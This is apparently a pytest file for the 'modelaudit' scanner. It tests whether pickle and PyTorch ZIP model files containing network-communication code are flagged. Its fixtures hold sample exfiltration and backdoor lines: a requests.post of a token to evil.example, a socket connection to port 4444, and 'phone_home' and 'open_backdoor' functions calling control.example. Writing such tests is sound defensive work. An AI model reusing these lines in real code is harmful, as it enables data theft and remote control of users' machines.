"""Network checks emitted by the pickle and PyTorch ZIP adapters."""

import pickle
import zipfile
from pathlib import Path

import pytest

from modelaudit.scanner_results import Check, CheckStatus, IssueSeverity, ScanResult
from modelaudit.scanners.pickle_scanner import PickleScanner
from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner
from modelaudit.utils.file.detection import is_pytorch_zip_archive


def _network_checks(result: ScanResult) -> list[Check]:
    return [check for check in result.checks if check.name == "Network Communication Detection"]


def test_pickle_network_toggle_preserves_other_findings(tmp_path: Path) -> None:
    model = tmp_path / "model.pkl"
    model.write_bytes(
        pickle.dumps(
            {
                "c2_server": "http://control.example/upload",
                "malware_config": {"backdoor": True},
                "code": (
                    b"import socket\nimport requests\n"
                    b"requests.post('http://evil.example/steal?token=fixture-secret', json=data)\n"
                    b"socket.connect(('192.168.1.100', 4444))\n"
                ),
                "dangerous": b"import os\nos.system('id')",
                "jit_code": b"torch.ops.aten.system('echo pwned')",
            }
        )
    )

    result = PickleScanner().scan(str(model))
    network = _network_checks(result)
    assert all(c.status == CheckStatus.FAILED for c in network)
    assert {c.rule_code for c in network} <= {f"S{n}" for n in range(301, 311)}
    critical = {(c.rule_code, c.details.get("pattern")) for c in network if c.severity == IssueSeverity.CRITICAL}
    assert {
        ("S301", "import socket"),
        ("S302", "import requests"),
        ("S310", "c2_server"),
        ("S310", "backdoor"),
    } <= critical
    assert any(c.rule_code == "S308" and c.severity == IssueSeverity.WARNING for c in network)
    assert ("S309", "evil.example") in {
        (c.rule_code, c.details.get("domain")) for c in network if c.severity == IssueSeverity.CRITICAL
    }
    assert any(
        c.rule_code == "S309"
        and c.severity == IssueSeverity.WARNING
        and c.details.get("contains_credentials") is True
        and c.details.get("url", "").partition("?")[0] == "http://evil.example/steal"
        for c in network
    )

    disabled = PickleScanner(config={"check_network_comm": False}).scan(str(model))
    assert not any("Network Communication" in c.name for c in disabled.checks)
    for scan in (result, disabled):
        critical_rules = {issue.rule_code for issue in scan.issues if issue.severity == IssueSeverity.CRITICAL}
        assert {"S201", "S501"} <= critical_rules


@pytest.mark.parametrize(
    "metadata",
    [
        {
            "model_state": {"layer1.weight": [1.0, 2.0], "layer1.bias": [0.1]},
            "optimizer_state": {"lr": 0.001},
            "version": "1.0.0",
            "description": "Model documentation includes import socket and requests.get examples.",
        },
        {"homepage": "https://huggingface.co/meta-llama/Llama-2-7b"},
    ],
    ids=["description", "homepage"],
)
def test_pickle_passive_metadata_and_weights_stay_clean(tmp_path: Path, metadata: dict[str, object]) -> None:
    model = tmp_path / "model.pkl"
    model.write_bytes(pickle.dumps(metadata))
    result = PickleScanner().scan(str(model))
    [check] = _network_checks(result)
    assert check.status == CheckStatus.PASSED
    assert "No network communication patterns detected" in check.message
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def test_pytorch_zip_attributes_network_code_to_its_member(tmp_path: Path) -> None:
    model = tmp_path / "model.pt"
    with zipfile.ZipFile(model, "w") as archive:
        archive.writestr("version", "3\n")
        archive.writestr(
            "data.pkl",
            pickle.dumps(
                {"state_dict": {"layer1.weight": [1.0]}, "network_config": "connect_to: control.example:1337"}
            ),
        )
        archive.writestr(
            "network_module.py",
            "import urllib.request\n"
            "import socket\n"
            "c2_server = 'http://control.example'\n"
            "def phone_home():\n"
            "    urllib.request.urlopen(c2_server + '/beacon')\n"
            "def open_backdoor():\n"
            "    socket.socket().connect(('0.0.0.0', 31337))\n",
        )
    assert is_pytorch_zip_archive(str(model))
    failures = [c for c in _network_checks(PyTorchZipScanner().scan(str(model))) if c.status == CheckStatus.FAILED]
    assert failures
    assert all(c.location == f"{model}:network_module.py" for c in failures)
    assert {"S301", "S302", "S310"} <= {c.rule_code for c in failures if c.severity == IssueSeverity.CRITICAL}
    assert any(c.rule_code == "S310" and c.details.get("pattern") == "backdoor" for c in failures)


def test_pytorch_zip_readme_prose_passes_network_check(tmp_path: Path) -> None:
    model = tmp_path / "model.pt"
    with zipfile.ZipFile(model, "w") as archive:
        archive.writestr("version", "3\n")
        archive.writestr("byteorder", "little")
        archive.writestr("data.pkl", pickle.dumps({"state_dict": {"layer1.weight": [1.0, 2.0]}}))
        archive.writestr(
            "metadata/README.md", "This README says import socket and requests.get can be used in client examples."
        )
    checks = _network_checks(PyTorchZipScanner().scan(str(model)))
    assert {c.status for c in checks} == {CheckStatus.PASSED}
    assert any(c.location == str(model) for c in checks)
